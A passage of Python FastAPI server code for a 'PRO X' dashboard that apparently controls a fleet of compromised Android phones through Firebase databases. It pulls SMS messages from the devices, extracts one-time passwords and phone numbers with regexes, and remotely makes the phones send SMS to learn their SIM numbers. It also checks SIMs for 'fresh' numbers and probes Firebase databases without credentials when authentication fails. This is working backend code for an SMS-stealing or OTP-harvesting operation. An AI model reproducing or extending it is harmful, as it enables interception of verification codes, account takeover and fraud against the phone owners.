                "FROM sms_event_feed ORDER BY id DESC LIMIT ?",
                (limit,),
            ).fetchall()
    return {
        "ok": True,
        "events": [
            {
                "id": r[0], "at": r[1], "device_key": r[2], "device_id": r[3],
                "device_name": r[4], "database_host": r[5], "sender": r[6],
                "timestamp": r[7], "forwarded": bool(r[8]),
            }
            for r in rows
        ],
    }

@app.get("/api/settings", dependencies=[Depends(require_dashboard_auth)])
async def get_system_settings():
    with db_conn() as conn:
        rows = conn.execute("SELECT key, value, updated_at FROM system_settings").fetchall()
    settings = {r[0]: r[1] for r in rows}
    return {"ok": True, "settings": settings, "alerts_paused": settings.get("alerts_paused", "0") in ("1", "true", "on")}

@app.put("/api/settings", dependencies=[Depends(require_dashboard_auth)])
async def update_system_setting(payload: SystemSettingRequest):
    from datetime import datetime, timezone
    k = payload.key.strip()[:60]
    v = payload.value.strip()[:200]
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO system_settings(key,value,updated_at) VALUES(?,?,?) "
            "ON CONFLICT(key) DO UPDATE SET value=excluded.value, updated_at=excluded.updated_at",
            (k, v, datetime.now(timezone.utc).isoformat()),
        )
    audit_event("settings.update", f"{k}={v}")
    return {"ok": True, "key": k, "value": v}

@app.post("/api/firebase/poll-now", dependencies=[Depends(require_dashboard_auth)])
async def trigger_firebase_poll_now():
    started = time.monotonic()
    await _firebase_poll_once()
    elapsed_ms = int((time.monotonic() - started) * 1000)
    audit_event("firebase.poll_manual", f"duration_ms={elapsed_ms}")
    return {"ok": True, "duration_ms": elapsed_ms}

@app.get("/api/export/snapshot.json", dependencies=[Depends(require_dashboard_auth)])
async def export_snapshot_json():
    with db_conn() as conn:
        aliases = [{"device_key": r[0], "alias": r[1]} for r in conn.execute("SELECT device_key, alias FROM device_aliases").fetchall()]
        tags = [{"device_key": r[0], "tag": r[1]} for r in conn.execute("SELECT device_key, tag FROM device_tags").fetchall()]
        notes = [{"device_key": r[0], "note": r[1]} for r in conn.execute("SELECT device_key, note FROM device_notes").fetchall()]
        watches = [{"device_key": r[0], "enabled": bool(r[1])} for r in conn.execute("SELECT device_key, enabled FROM telegram_device_watches").fetchall()]
        presets = [{"name": r[0], "services": json.loads(r[1] or "[]")} for r in conn.execute("SELECT name, services_json FROM check_presets").fetchall()]
        providers = [{"sender": r[0], "selected": bool(r[1])} for r in conn.execute("SELECT sender, selected FROM telegram_providers").fetchall()]
        all_row = conn.execute("SELECT all_selected FROM telegram_provider_state WHERE id=1").fetchone()
    return {
        "version": "PRO_X_V7_ULTIMATE",
        "aliases": aliases,
        "tags": tags,
        "notes": notes,
        "watches": watches,
        "presets": presets,
        "providers": providers,
        "all_providers": bool(all_row and all_row[0]),
    }

@app.post("/api/import/snapshot", dependencies=[Depends(require_dashboard_auth)])
async def import_snapshot_json(payload: SnapshotImportRequest):
    from datetime import datetime, timezone
    now = datetime.now(timezone.utc).isoformat()
    with db_conn() as conn:
        for item in payload.aliases[:500]:
            k, v = str(item.get("device_key", "")).strip(), str(item.get("alias", "")).strip()
            if k and v:
                conn.execute("INSERT OR REPLACE INTO device_aliases(device_key,alias,updated_at) VALUES(?,?,?)", (k, v, now))
        for item in payload.tags[:500]:
            k, v = str(item.get("device_key", "")).strip(), str(item.get("tag", "")).strip()
            if k and v:
                conn.execute("INSERT OR REPLACE INTO device_tags(device_key,tag,updated_at) VALUES(?,?,?)", (k, v, now))
        for item in payload.notes[:500]:
            k, v = str(item.get("device_key", "")).strip(), str(item.get("note", "")).strip()
            if k and v:
                conn.execute("INSERT OR REPLACE INTO device_notes(device_key,note,updated_at) VALUES(?,?,?)", (k, v, now))
        for item in payload.watches[:500]:
            k = str(item.get("device_key", "")).strip()
            if k:
                conn.execute("INSERT OR REPLACE INTO telegram_device_watches(device_key,enabled,updated_at) VALUES(?,?,?)", (k, 1 if item.get("enabled") else 0, now))
        for item in payload.presets[:100]:
            n = str(item.get("name", "")).strip()
            svcs = item.get("services") if isinstance(item.get("services"), list) else []
            if n and svcs:
                conn.execute("INSERT OR REPLACE INTO check_presets(name,services_json,updated_at) VALUES(?,?,?)", (n, json.dumps(svcs), now))
        for item in payload.providers[:1000]:
            s = str(item.get("sender", "")).strip()
            if s:
                conn.execute("INSERT OR REPLACE INTO telegram_providers(sender,selected) VALUES(?,?)", (s, 1 if item.get("selected") else 0))
        conn.execute("UPDATE telegram_provider_state SET all_selected=? WHERE id=1", (1 if payload.all_providers else 0,))
    audit_event("snapshot.import", f"aliases={len(payload.aliases)} tags={len(payload.tags)} presets={len(payload.presets)}")
    return {"ok": True}


# --- PRO X V21 Persistent Verified Numbers File + SQLite + Deduplicated Auto-Discovery ---

VERIFIED_JSON_PATH = Path(DB_PATH).resolve().parent / "verified_numbers.json"

def _load_verified_json_file() -> dict:
    try:
        if VERIFIED_JSON_PATH.is_file():
            data = json.loads(VERIFIED_JSON_PATH.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return data
    except Exception:
        pass
    return {"verified": {}, "dispatched": {}}

def _save_verified_json_file(data: dict) -> None:
    try:
        VERIFIED_JSON_PATH.parent.mkdir(parents=True, exist_ok=True)
        VERIFIED_JSON_PATH.write_text(json.dumps(data, indent=2, sort_keys=True), encoding="utf-8")
    except Exception:
        pass

def _persist_verified_number(device_key: str, device_id: str, host: str, phone: str, sim_slot: int, verified_by: str) -> None:
    from datetime import datetime, timezone
    now = datetime.now(timezone.utc).isoformat()
    slot_norm = 0 if int(sim_slot) == 0 else 1
    jdata = _load_verified_json_file()
    vmap = jdata.setdefault("verified", {})
    existing_rec = vmap.get(device_id) if isinstance(vmap.get(device_id), dict) else {}
    # Prevent SIM 1 (slot 1) from duplicating SIM 0 (slot 0)'s exact same phone number if Android fell back to SIM 0
    if slot_norm == 1 and existing_rec.get("sim0") and existing_rec.get("sim0") == phone:
        return
    with db_conn() as conn:
        if slot_norm == 1:
            s0_row = conn.execute("SELECT phone FROM verified_device_numbers WHERE (device_id=? OR device_key=?) AND sim_slot=0 LIMIT 1", (device_id[:180], device_key[:360])).fetchone()
            if s0_row and s0_row[0] == phone:
                return
        conn.execute(
            "INSERT INTO verified_device_numbers(device_key,device_id,host,phone,sim_slot,verified_by,updated_at) VALUES(?,?,?,?,?,?,?) "
            "ON CONFLICT(device_key, sim_slot) DO UPDATE SET device_id=excluded.device_id, host=excluded.host, phone=excluded.phone, verified_by=excluded.verified_by, updated_at=excluded.updated_at",
            (device_key[:360], device_id[:180], host[:180], phone, slot_norm, verified_by[:120], now),
        )
        conn.execute(
            "INSERT OR IGNORE INTO verified_ping_dispatched(device_key,sim_slot,dispatched_at) VALUES(?,?,?)",
            (device_key[:360], slot_norm, now),
        )
    jdata = _load_verified_json_file()
    vmap = jdata.setdefault("verified", {})
    rec = vmap.get(device_id) if isinstance(vmap.get(device_id), dict) else {"device_id": device_id, "device_key": device_key, "host": host, "sim0": "", "sim1": ""}
    rec["sim0" if slot_norm == 0 else "sim1"] = phone
    rec["phone"] = rec.get("sim0") or rec.get("sim1") or phone
    rec["verified_by"] = verified_by
    rec["updated_at"] = now
    vmap[device_id] = rec
    vmap[device_key] = rec
    dmap = jdata.setdefault("dispatched", {})
    dmap[f"{device_id}:{slot_norm}"] = now
    dmap[f"{device_key}:{slot_norm}"] = now
    _save_verified_json_file(jdata)


class VerifiedNumberItem(BaseModel):
    device_key: str = Field(min_length=1, max_length=360)
    device_id: str = Field(min_length=1, max_length=180)
    host: str = Field(default="local", max_length=180)
    phone: str = Field(min_length=10, max_length=20)
    sim_slot: int = Field(default=0, ge=0, le=2)  # 0 = SIM 0 (Slot 1), 1 = SIM 1 (Slot 2)
    verified_by: str = Field(default="PING_SMS", max_length=120)

class VerifiedNumbersSyncRequest(BaseModel):
    items: list[VerifiedNumberItem] = Field(default_factory=list)

class PingBroadcastRequest(BaseModel):
    receiver_number: str = Field(min_length=10, max_length=20)
    sim_mode: str = Field(default="both", max_length=20)  # "both" (0 & 1), "0" (SIM 0), "1" (SIM 1)
    only_unknown_numbers: bool = True
    only_online: bool = True
    device_keys: list[str] = Field(default_factory=list)

    @field_validator("receiver_number")
    @classmethod
    def clean_receiver(cls, value):
        digits = re.sub(r"\D", "", str(value or ""))
        if len(digits) == 12 and digits.startswith("91"):
            digits = digits[2:]
        elif len(digits) == 11 and digits.startswith("0"):
            digits = digits[1:]
        if not re.fullmatch(r"[6-9]\d{9}", digits):
            raise ValueError("Enter a valid 10-digit Indian receiver mobile number")
        return digits

@app.get("/api/devices/verified-numbers", dependencies=[Depends(require_dashboard_auth)])
async def list_verified_device_numbers():
    jdata = _load_verified_json_file()
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT device_key, device_id, host, phone, sim_slot, verified_by, updated_at "
            "FROM verified_device_numbers ORDER BY updated_at DESC"
        ).fetchall()
    return {
        "ok": True,
        "verified": [
            {
                "device_key": r[0], "device_id": r[1], "host": r[2],
                "phone": r[3], "sim_slot": r[4], "verified_by": r[5], "updated_at": r[6],
            }
            for r in rows
        ],
        "file_verified": jdata.get("verified", {}),
        "dispatched": jdata.get("dispatched", {}),
    }

class DispatchedPingMarkRequest(BaseModel):
    keys: list[str] = Field(default_factory=list)

@app.post("/api/devices/ping-dispatched", dependencies=[Depends(require_dashboard_auth)])
async def mark_ping_dispatched(payload: DispatchedPingMarkRequest):
    from datetime import datetime, timezone
    now = datetime.now(timezone.utc).isoformat()
    jdata = _load_verified_json_file()
    dmap = jdata.setdefault("dispatched", {})
    with db_conn() as conn:
        for raw_k in payload.keys:
            k = str(raw_k or "").strip()[:360]
            if not k:
                continue
            dmap[k] = now
            dev_k, _, sl = k.rpartition(":")
            if dev_k and sl in ("0", "1"):
                conn.execute("INSERT OR IGNORE INTO verified_ping_dispatched(device_key,sim_slot,dispatched_at) VALUES(?,?,?)", (dev_k, int(sl), now))
    _save_verified_json_file(jdata)
    return {"ok": True}

@app.post("/api/devices/verified-numbers/sync", dependencies=[Depends(require_dashboard_auth)])
async def sync_verified_device_numbers(payload: VerifiedNumbersSyncRequest):
    saved = 0
    for it in payload.items:
        digits = re.sub(r"\D", "", it.phone)
        phone = digits[-10:] if len(digits) >= 10 else ""
        if not re.fullmatch(r"[6-9]\d{9}", phone):
            continue
        slot_norm = 0 if it.sim_slot == 0 else 1
        _persist_verified_number(it.device_key.strip(), it.device_id.strip(), it.host.strip(), phone, slot_norm, it.verified_by)
        saved += 1
    if saved:
        audit_event("device.verified_numbers.sync", f"saved={saved}")
    return {"ok": True, "saved": saved}

@app.post("/api/devices/ping-discover", dependencies=[Depends(require_dashboard_auth)])
async def trigger_ping_discovery(payload: PingBroadcastRequest):
    from datetime import datetime, timezone
    inv = await unified_device_inventory(online_only=payload.only_online)
    devices = inv.get("devices", [])
    explicit_keys = {k.strip() for k in payload.device_keys if k.strip()}

    targets = []
    for dev in devices:
        if explicit_keys and dev["device_key"] not in explicit_keys and dev["id"] not in explicit_keys:
            continue
        if payload.only_unknown_numbers and dev.get("phone"):
            continue
        if re.sub(r"\D", "", str(dev.get("phone") or ""))[-10:] == payload.receiver_number:
            continue
        targets.append(dev)

    with db_conn() as conn:
        acc_map = {
            r[0]: (r[1], _fernet().decrypt(bytes(r[2])).decode())
            for r in conn.execute("SELECT host, database_url, encrypted_auth FROM firebase_accounts").fetchall()
        }

    queued = 0
    failed = 0
    mode = payload.sim_mode.strip().lower()
    sim_indices = [0] if mode == "0" else ([1] if mode == "1" else [0, 1])
    async with httpx.AsyncClient(timeout=12) as client:
        for dev in targets:
            acc = acc_map.get(dev["host"])
            if not acc:
                failed += 1
                continue
            db_url, auth = acc
            jdata = _load_verified_json_file()
            dmap = jdata.get("dispatched", {})
            for sim_idx in sim_indices:
                if payload.only_unknown_numbers:
                    if sim_idx == 0 and dev.get("sim0_phone"):
                        continue
                    if sim_idx == 1 and dev.get("sim1_phone"):
                        continue
                    if f"{dev['id']}:{sim_idx}" in dmap or f"{dev['device_key']}:{sim_idx}" in dmap:
                        continue
                # APK sendSms uses 1-based `from` (1 for SIM 0, 2 for SIM 1), while message carries exact 0 or 1 index
                apk_from_slot = sim_idx + 1
                ping_msg = f"PROX-ID:{dev['id']}|SIM:{sim_idx}"
                try:
                    resp = await client.put(
                        f"{db_url}/clients/{quote(dev['id'], safe='')}/webhookEvent/sendSms.json",
                        params={"auth": auth},
                        json={
                            "from": apk_from_slot,
                            "to": "+91" + payload.receiver_number,
                            "message": ping_msg,
                            "isSended": False,
                        },
                    )
                    if resp.status_code == 200:
                        queued += 1
                        jdata = _load_verified_json_file()
                        dmap = jdata.setdefault("dispatched", {})
                        dmap[f"{dev['id']}:{sim_idx}"] = datetime.now(timezone.utc).isoformat()
                        dmap[f"{dev['device_key']}:{sim_idx}"] = datetime.now(timezone.utc).isoformat()
                        _save_verified_json_file(jdata)
                    else:
                        failed += 1
                except Exception:
                    failed += 1
                if len(sim_indices) > 1:
                    await asyncio.sleep(1.2)

    audit_event("device.ping_discover", f"receiver={payload.receiver_number} targets={len(targets)} queued={queued} failed={failed}")
    return {
        "ok": True,
        "receiver_number": payload.receiver_number,
        "targeted_devices": len(targets),
        "sms_queued": queued,
        "failed": failed,
    }


@app.get("/api/check/find-fresh", dependencies=[Depends(require_dashboard_auth)])
async def find_fresh_device_sim(service: str, online_only: bool = True, max_checks: int = 8):
    clean_svc = CheckRequest.clean_service(service)
    inv = await unified_device_inventory(online_only=online_only)
    devices = inv.get("devices", [])
    checked = []
    checks_done = 0
    for dev in devices:
        for sim_idx, ph in [(0, dev.get("sim0_phone") or ""), (1, dev.get("sim1_phone") or ""), (0, dev.get("phone") or "")]:
            if not ph or any(x["phone"] == ph for x in checked):
                continue
            cached = cache_get(clean_svc, ph)
            if cached:
                res = cached
            else:
                if checks_done >= max(1, min(int(max_checks), 20)):
                    continue
                checks_done += 1
                res = await _check_number_nex(CheckRequest(service=clean_svc, number=ph))
            verdict = res.get("verdict", "UNKNOWN")
            entry = {
                "service": clean_svc,
                "phone": ph,
                "sim_slot": sim_idx,
                "verdict": verdict,
                "operator": res.get("operator"),
                "cached": bool(res.get("cached")),
                "device_key": dev["device_key"],
                "device_id": dev["id"],
                "device_name": dev["alias"] or dev["name"],
                "online": dev["online"],
            }
            checked.append(entry)
            if verdict == "EMPTY":
                return {"ok": True, "found": True, "fresh_sim": entry, "checked": checked}
    return {"ok": True, "found": False, "fresh_sim": None, "checked": checked}


@app.get("/api/telecom/lookup")
async def telecom_number_lookup(number: str, sender: str = ""):
    try:
        from .telecom_intelligence import lookup_indian_number, classify_sender_id
    except ImportError:
        from telecom_intelligence import lookup_indian_number, classify_sender_id
    info = lookup_indian_number(number)
    sender_info = classify_sender_id(sender) if sender else {}
    return {"ok": True, "telecom": info, "sender": sender_info}


async def _auto_pilot_ping_unverified():
    """If auto_ping_receiver is configured in system_settings, automatically queue SIM 0 & SIM 1 pings for online unverified devices."""
    with db_conn() as conn:
        row = conn.execute("SELECT value FROM system_settings WHERE key='auto_ping_receiver'").fetchone()
    rx = re.sub(r"\D", "", str(row[0] if row else ""))[-10:] if row else ""
    if not re.fullmatch(r"[6-9]\d{9}", rx):
        return
    try:
        await trigger_ping_discovery(PingBroadcastRequest(receiver_number=rx, sim_mode="both", only_unknown_numbers=True, only_online=True))
    except Exception:
        pass


@app.get("/api/firebase/bootstrap", dependencies=[Depends(require_dashboard_auth)])
async def bootstrap_firebase_accounts():
    """Returns ordered Firebase accounts for local direct URL routing (/1, /2, /all) on the same machine."""
    with db_conn() as conn:
        rows = conn.execute("SELECT host, database_url, encrypted_auth, updated_at FROM firebase_accounts ORDER BY rowid ASC").fetchall()
    out = []
    for idx, (host, db_url, enc_auth, updated_at) in enumerate(rows, start=1):
        try:
            key = _fernet().decrypt(bytes(enc_auth)).decode()
            out.append({"slot": idx, "host": host, "url": db_url, "key": key, "updated_at": updated_at})
        except Exception:
            continue
    return {"ok": True, "accounts": out}

# --- PRO X V22 Direct Developer API Hub (/api, /api/all-numbers, /api/all-sms, /api/latest-otp, /api/devices, /api/send-sms, /api/docs/download) ---

from fastapi.responses import PlainTextResponse, HTMLResponse

_DEV_OTP_PATTERNS = [
    re.compile(r"(?:one[\s-]?time\s+password|OTP|verification(?:\s+code)?|security\s+code|passcode|login\s+code|authentication\s+code|\bcode\b)\s*(?:(?:is|:|=|-)\s*){0,2}[^0-9]{0,28}(\d{4,8})(?!\d)", re.I),
    re.compile(r"(?<!\d)(\d{4,8})(?!\d)\D{0,30}(?:(?:is|as)\s+(?:your\s+)?)?(?:one[\s-]?time\s+password|OTP|verification(?:\s+code)?|security\s+code|passcode|login\s+code|authentication\s+code|\bcode\b)", re.I),
    re.compile(r"\b(?:use|enter|type|submit)\s+(\d{4,8})(?!\d)\s+(?:to|for)\s+(?:log\s*in|login|sign\s*in|verify|complete|confirm)", re.I),
    re.compile(r"\b(?:your\s+)?(?:OTP|code)\b[^\d]{0,24}(\d{4,8})(?!\d)", re.I),
]

_DEV_PHONE_RE = re.compile(r"(?:\+?\s*91[\s.\-]*|0)?([6-9]\d{4}[\s.\-]?\d{5}|[6-9]\d{2}[\s.\-]\d{3}[\s.\-]\d{4})\b")
_DEV_SKIP_PREFIX_RE = re.compile(r"(?:utr|rrn|ref(?:erence)?|txn|txnid|order|awb|invoice|a/c|acct|account|imps|neft|pnr)\s*[:#\-.]*\s*$", re.I)

def _dev_extract_otp(body: str) -> str:
    clean = re.sub(r"[\u200B-\u200D\uFEFF]", " ", str(body or ""))
    for pat in _DEV_OTP_PATTERNS:
        m = pat.search(clean)
        if m:
            return m.group(1)
    return ""

def _dev_extract_phones_from_text(text: str) -> list[str]:
    raw = str(text or "")
    found = []
    for m in _DEV_PHONE_RE.finditer(raw):
        start_idx = m.start()
        prefix_ctx = raw[max(0, start_idx - 22):start_idx]
        if _DEV_SKIP_PREFIX_RE.search(prefix_ctx):
            continue
        digits = re.sub(r"\D", "", m.group(1) or "")
        if len(digits) == 10 and digits[0] in "6789" and len(set(digits)) > 2 and digits not in found:
            found.append(digits)
    return found

def _dev_clean_10_digit_phone(val: str) -> str:
    digits = re.sub(r"\D", "", str(val or ""))
    if len(digits) == 12 and digits.startswith("91"):
        digits = digits[2:]
    elif len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]
    if len(digits) == 10 and digits[0] in "6789" and len(set(digits)) > 2:
        return digits
    return ""

def _dev_parse_timestamp_ms(msg: dict) -> int:
    for k in ("timestamp", "timeStamp", "sortTime", "createdAt", "date", "time"):
        v = msg.get(k)
        if v is None or v == "":
            continue
        if isinstance(v, (int, float)):
            return int(v * 1000) if v < 1e12 else int(v)
        s = str(v).strip()
        if s.isdigit():
            n = int(s)
            return n * 1000 if n < 1e12 else n
    return 0

def _dev_resolve_base_url(request: Request) -> str:
    ext = (os.getenv("RENDER_EXTERNAL_URL", "") or os.getenv("PUBLIC_BASE_URL", "")).strip().rstrip("/")
    if ext:
        return ext
    proto = request.headers.get("x-forwarded-proto") or request.url.scheme or "https"
    host = request.headers.get("x-forwarded-host") or request.headers.get("host") or request.url.netloc or "localhost:8000"
    return f"{proto}://{host}".rstrip("/")

# ─── Shared Connection-Pooled HTTP Client & Circuit Breaker ──────────────────
_SHARED_HTTP_CLIENT: httpx.AsyncClient | None = None
_HOST_CIRCUIT_BREAKER: dict = {}  # host -> {"fails": int, "until": float}

def _get_http_client() -> httpx.AsyncClient:
    global _SHARED_HTTP_CLIENT
    if _SHARED_HTTP_CLIENT is None or _SHARED_HTTP_CLIENT.is_closed:
        _SHARED_HTTP_CLIENT = httpx.AsyncClient(
            timeout=httpx.Timeout(4.0, connect=2.0),
            limits=httpx.Limits(max_connections=160, max_keepalive_connections=64, keepalive_expiry=30.0),
        )
    return _SHARED_HTTP_CLIENT

def _cb_is_open(host: str) -> bool:
    st = _HOST_CIRCUIT_BREAKER.get(host)
    if not st:
        return False
    if time.monotonic() < st.get("until", 0.0):
        return True
    _HOST_CIRCUIT_BREAKER.pop(host, None)
    return False

def _cb_record_fail(host: str):
    st = _HOST_CIRCUIT_BREAKER.get(host) or {"fails": 0, "until": 0.0}
    st["fails"] += 1
    if st["fails"] >= 3:
        st["until"] = time.monotonic() + 60.0
    _HOST_CIRCUIT_BREAKER[host] = st

def _cb_record_ok(host: str):
    _HOST_CIRCUIT_BREAKER.pop(host, None)

# ─── Backend-Driven 0ms Delta Engine ─────────────────────────────────────────
_DELTA_STATE = {
    "seq": 0,
    "last_poll_ts": 0.0,
    "devices": {},    # device_key -> (seq, dict)
    "messages": {},   # msg_uid -> (seq, dict)
    "subscribers": set(),  # set[asyncio.Queue]
    "warming": False,
}

def _publish_delta(changed_devices: list = None, new_messages: list = None):
    changed_devices = changed_devices or []
    new_messages = new_messages or []
    if not changed_devices and not new_messages:
        return _DELTA_STATE["seq"]
    _DELTA_STATE["seq"] += 1
    seq = _DELTA_STATE["seq"]
    for d in changed_devices:
        dk = d.get("device_key") or f"{d.get('host', '')}::{d.get('id', '')}"
        if dk:
            _DELTA_STATE["devices"][dk] = (seq, d)
    for m in new_messages:
        mk = m.get("uid") or f"{m.get('host', '')}:{m.get('device_id', '')}:{m.get('firebase_key', '')}:{m.get('timestamp', '')}:{m.get('sender', '')}"
        if mk:
            _DELTA_STATE["messages"][mk] = (seq, m)
    # Keep in-memory message buffer bounded to latest 500
    if len(_DELTA_STATE["messages"]) > 500:
        sorted_keys = sorted(_DELTA_STATE["messages"].keys(), key=lambda k: _DELTA_STATE["messages"][k][0])
        for old_k in sorted_keys[:-500]:
            _DELTA_STATE["messages"].pop(old_k, None)
    payload = {"seq": seq, "devices": changed_devices, "messages": new_messages[:50]}
    dead = []
    for q in list(_DELTA_STATE["subscribers"]):
        try:
            q.put_nowait(payload)
        except Exception:
            dead.append(q)
    for q in dead:
        _DELTA_STATE["subscribers"].discard(q)
    return seq

def _ingest_snapshot_to_delta(snapshot: dict):
    if not isinstance(snapshot, dict):
        return
    _DELTA_STATE["last_poll_ts"] = time.monotonic()
    changed_devs = []
    for d in snapshot.get("devices", []):
        dk = f"{d.get('host', '')}::{d.get('id', '')}"
        prev = _DELTA_STATE["devices"].get(dk)
        if not prev or prev[1].get("online") != d.get("online") or prev[1].get("last_seen") != d.get("last_seen") or prev[1].get("sms_count") != d.get("sms_count"):
            d_copy = dict(d)
            d_copy["device_key"] = dk
            changed_devs.append(d_copy)
    new_msgs = []
    for m in snapshot.get("messages", [])[:100]:
        mk = f"{m.get('host', '')}:{m.get('device_id', '')}:{m.get('firebase_key', '')}:{m.get('timestamp', '')}:{m.get('sender', '')}"
        if mk not in _DELTA_STATE["messages"]:
            m_copy = dict(m)
            m_copy["uid"] = mk
            new_msgs.append(m_copy)
    if changed_devs or new_msgs:
        _publish_delta(changed_devs, new_msgs)

async def _warm_delta_bg():
    if _DELTA_STATE["warming"]:
        return
    _DELTA_STATE["warming"] = True
    try:
        snap = await _fetch_fleet_snapshot(per_device_limit=50, force_refresh=True)
        _ingest_snapshot_to_delta(snap)
    except Exception:
        pass
    finally:
        _DELTA_STATE["warming"] = False

_FLEET_CACHE = {"ts": 0.0, "data": None}
_FLEET_CACHE_LOCK = asyncio.Lock()

async def _fetch_fleet_snapshot(
    account_filter: str = "all",
    per_device_limit: int = 100,
    force_refresh: bool = False,
    adhoc_firebase_url: str = "",
    adhoc_firebase_key: str = "123",
) -> dict:
    try:
        from .telegram_control import DEVICE_NODES, _device_name, _device_phone, _is_online
    except ImportError:
        from telegram_control import DEVICE_NODES, _device_name, _device_phone, _is_online

    now_mono = time.monotonic()
    can_use_cache = (not force_refresh) and (not adhoc_firebase_url) and account_filter in ("all", "", "*") and per_device_limit <= 100
    if can_use_cache and _FLEET_CACHE["data"] is not None and (now_mono - _FLEET_CACHE["ts"]) < 3.5:
        return _FLEET_CACHE["data"]
    if can_use_cache:
        async with _FLEET_CACHE_LOCK:
            if _FLEET_CACHE["data"] is not None and (time.monotonic() - _FLEET_CACHE["ts"]) < 3.5:
                return _FLEET_CACHE["data"]

    with db_conn() as conn:
        rows = conn.execute("SELECT host, database_url, encrypted_auth FROM firebase_accounts ORDER BY rowid ASC").fetchall()
        aliases = {r[0]: r[1] for r in conn.execute("SELECT device_key, alias FROM device_aliases").fetchall()}
        verified_rows = conn.execute("SELECT device_key, device_id, sim_slot, phone FROM verified_device_numbers ORDER BY sim_slot ASC").fetchall()

    jdata = _load_verified_json_file()
    file_verified = jdata.get("verified", {}) if isinstance(jdata, dict) else {}

    verified_slots_by_id = defaultdict(dict)
    verified_slots_by_key = defaultdict(dict)
    for r_k, r_id, r_sim, r_ph in verified_rows:
        ph = _dev_clean_10_digit_phone(r_ph)
        if ph:
            verified_slots_by_key[r_k][int(r_sim)] = ph
            verified_slots_by_id[r_id][int(r_sim)] = ph
    for k, v in file_verified.items():
        if isinstance(v, dict):
            s0 = _dev_clean_10_digit_phone(v.get("sim0", ""))
            s1 = _dev_clean_10_digit_phone(v.get("sim1", ""))
            if s0:
                verified_slots_by_id[k][0] = s0
                verified_slots_by_key[k][0] = s0
            if s1:
                verified_slots_by_id[k][1] = s1
                verified_slots_by_key[k][1] = s1

    accounts_to_query = []
    for idx, (host, db_url, enc_auth) in enumerate(rows, start=1):
        try:
            auth = _fernet().decrypt(bytes(enc_auth)).decode()
            accounts_to_query.append({"slot": idx, "host": host, "url": db_url.rstrip("/"), "auth": auth})
        except Exception:
            continue

    if adhoc_firebase_url:
        clean_url = adhoc_firebase_url.strip().rstrip("/")
        if clean_url.startswith("https://"):
            adhoc_host = clean_url.split("/")[2].lower()
            accounts_to_query = [{"slot": 1, "host": adhoc_host, "url": clean_url, "auth": (adhoc_firebase_key or "123").strip()}]

    acc_filter_norm = (account_filter or "all").strip().lower()
    if acc_filter_norm not in ("all", "", "*"):
        filtered_accs = []
        for acc in accounts_to_query:
            if acc_filter_norm == str(acc["slot"]) or acc_filter_norm in acc["host"].lower() or acc_filter_norm in acc["url"].lower():
                filtered_accs.append(acc)
        accounts_to_query = filtered_accs

    all_devices = []
    all_messages = []
    numbers_map = {}  # 10-digit number -> item metadata

    def _register_number(num: str, source: str, sim_slot: int | None, verified: bool, dev_obj: dict):
        if not num:
            return
        existing = numbers_map.get(num)
        if existing:
            if verified and not existing["verified"]:
                existing["verified"] = True
                existing["source"] = source
                existing["sim_slot"] = sim_slot
            if dev_obj.get("online") and not existing["online"]:
                existing["online"] = True
            return
        numbers_map[num] = {
            "number": num,
            "number_91": f"+91{num}",
            "source": source,
            "sim_slot": sim_slot,
            "verified": bool(verified),
            "device_id": dev_obj.get("id", ""),
            "device_name": dev_obj.get("name", ""),
            "online": bool(dev_obj.get("online", False)),
            "network": dev_obj.get("network", ""),
            "host": dev_obj.get("host", ""),
            "account_slot": dev_obj.get("account_slot", 1),
        }

    msg_limit = max(1, min(int(per_device_limit or 50), 50))
    client = _get_http_client()
    if True:
        async def _probe_node(db_url: str, auth: str, node: str):
            try:
                node_url = f"{db_url}/{quote(node, safe='')}.json"
                r = await client.get(node_url, params={"auth": auth} if auth else None)
                if r.status_code in (401, 403) and auth:
                    r = await client.get(node_url)
                if r.status_code == 200:
                    val = r.json()
                    if isinstance(val, dict) and val:
                        return val
            except Exception:
                pass
            return None

        async def _fetch_single_account(acc: dict):
            slot = acc["slot"]
            host = acc["host"]
            db_url = acc["url"]
            auth = acc["auth"]
            dev_records = await _probe_node(db_url, auth, DEVICE_NODES[0]) or {}
            if not dev_records and len(DEVICE_NODES) > 1:
                alt_results = await asyncio.gather(
                    *[_probe_node(db_url, auth, n) for n in DEVICE_NODES[1:5]],
                    return_exceptions=True,
                )
                for ar in alt_results:
                    if isinstance(ar, dict) and ar:
                        dev_records = ar
                        break

            msg_records = {}
            try:
                shallow_url = f"{db_url}/messages.json"
                sr = await client.get(shallow_url, params={"auth": auth, "shallow": "true"} if auth else {"shallow": "true"})
                if sr.status_code in (401, 403) and auth:
                    sr = await client.get(shallow_url, params={"shallow": "true"})
                if sr.status_code == 200 and isinstance(sr.json(), dict):
                    dev_ids = list(sr.json().keys())
                    async def _fetch_dev_msgs(did: str):
                        try:
                            durl = f"{db_url}/messages/{quote(str(did), safe='')}.json"
                            p = {"orderBy": '"$key"', "limitToLast": str(msg_limit)}
                            if auth:
                                p["auth"] = auth
                            mr = await client.get(durl, params=p)
                            if mr.status_code in (401, 403) and auth:
                                mr = await client.get(durl, params={"orderBy": '"$key"', "limitToLast": str(msg_limit)})
                            if mr.status_code == 200 and isinstance(mr.json(), (dict, list)):
                                return str(did), mr.json()
                        except Exception:
                            pass
                        return str(did), None
                    d_res = await asyncio.gather(*[_fetch_dev_msgs(d) for d in dev_ids[:60]], return_exceptions=True)
                    for item in d_res:
                        if isinstance(item, tuple) and item[1] is not None:
                            msg_records[item[0]] = item[1]
            except Exception:
                msg_records = {}

            return slot, host, db_url, dev_records, msg_records

        _fleet_sem = asyncio.Semaphore(48)
        async def _fetch_single_account_bounded(acc: dict):
            host = acc["host"]
            if _cb_is_open(host):
                return acc["slot"], host, acc["url"], {}, {}
            async with _fleet_sem:
                try:
                    res = await asyncio.wait_for(_fetch_single_account(acc), timeout=4.5)
                    _cb_record_ok(host)
                    return res
                except Exception:
                    _cb_record_fail(host)
                    return acc["slot"], host, acc["url"], {}, {}

        acc_results = await asyncio.gather(*[_fetch_single_account_bounded(a) for a in accounts_to_query], return_exceptions=True)

    for res in acc_results:
        if isinstance(res, Exception) or not isinstance(res, tuple):
            continue
        slot, host, db_url, dev_records, msg_records = res
        dev_lookup = {}

        # First scan messages for any PROX-ID verification pings so verified numbers are 100% up to date
        for m_dev_id, raw_msgs in (msg_records or {}).items():
            if isinstance(raw_msgs, dict):
                m_iter = raw_msgs.items()
            elif isinstance(raw_msgs, list):
                m_iter = enumerate(raw_msgs)
            else:
                continue
